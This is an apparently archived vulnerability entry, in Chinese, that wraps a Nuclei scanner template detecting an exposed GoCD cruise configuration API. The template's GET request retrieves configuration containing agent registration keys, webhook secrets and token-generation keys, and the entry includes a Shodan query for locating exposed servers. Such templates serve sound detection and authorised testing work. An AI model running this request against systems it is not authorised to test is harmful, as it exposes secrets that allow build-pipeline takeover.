---
title: 'gocd-cruise-configuration: GoCd Cruise Configuration disclosure'
cve: ''
severity: 高危
type: ''
vendor: thoughtworks
product: gocd-cruise-configuration
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/gocd/gocd-cruise-configuration.yaml
biupoc_url: https://poc.biu.life/ti/j36qQgK3gn-69ADxZ4KoLsL3QGyYyLfJVxnJH0leD7AoE_TJhDpb05KBAoPUl0cqFqZhHwB0fLZqI9Ra-9aE2G2p02catpC9LDg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/gocd/gocd-cruise-configuration.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.6.3
- https://github.com/0xmaximus/final_freaking_nuclei_templates
- https://securityboulevard.com/2021/10/agent-007-pre-auth-takeover-of-build-pipelines-in-gocd-8/
- https://pulsesecurity.co.nz/advisories/GOCD-Multiple-Vulnerabilities
---

# gocd-cruise-configuration: GoCd Cruise Configuration disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/j36qQgK3gn-69ADxZ4KoLsL3QGyYyLfJVxnJH0leD7AoE_TJhDpb05KBAoPUl0cqFqZhHwB0fLZqI9Ra-9aE2G2p02catpC9LDg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：gocd-cruise-configuration
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

GoCd Cruise Configuration is exposed.

## PoC

```yaml
id: gocd-cruise-configuration

info:
  name: GoCd Cruise Configuration disclosure
  author: dhiyaneshDk
  severity: high
  description: GoCd Cruise Configuration is exposed.
  reference:
    - https://attackerkb.com/assessments/9101a539-4c6e-4638-a2ec-12080b7e3b50
    - https://blog.sonarsource.com/gocd-pre-auth-pipeline-takeover
    - https://twitter.com/wvuuuuuuuuuuuuu/status/1456316586831323140
  classification:
    cpe: cpe:2.3:a:thoughtworks:gocd:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    vendor: thoughtworks
    product: gocd
    shodan-query: http.title:"Create a pipeline - Go" html:"GoCD Version"
  tags: go,gocd,config,exposure,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/go/add-on/business-continuity/api/cruise_config"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "server agentAutoRegisterKey"
          - "webhookSecret"
          - "tokenGenerationKey"
        condition: and
# digest: 4b0a004830460221009ae3e7788e4c43c0caf3de36f1c164e15cb11cc1f0242f0e76315332b415249d0221008e40d3b767b562bed1a6209e99f25da720ba3bf3a7fae3c4655c56503ec59f37:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_gocd-cruise-configuration-gocd-cruise-configuration-disclosure.yaml`](../../pocs/2025/2025_gocd-cruise-configuration-gocd-cruise-configuration-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/gocd/gocd-cruise-configuration.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.6.3
- https://github.com/0xmaximus/final_freaking_nuclei_templates
- https://securityboulevard.com/2021/10/agent-007-pre-auth-takeover-of-build-pipelines-in-gocd-8/
- https://pulsesecurity.co.nz/advisories/GOCD-Multiple-Vulnerabilities
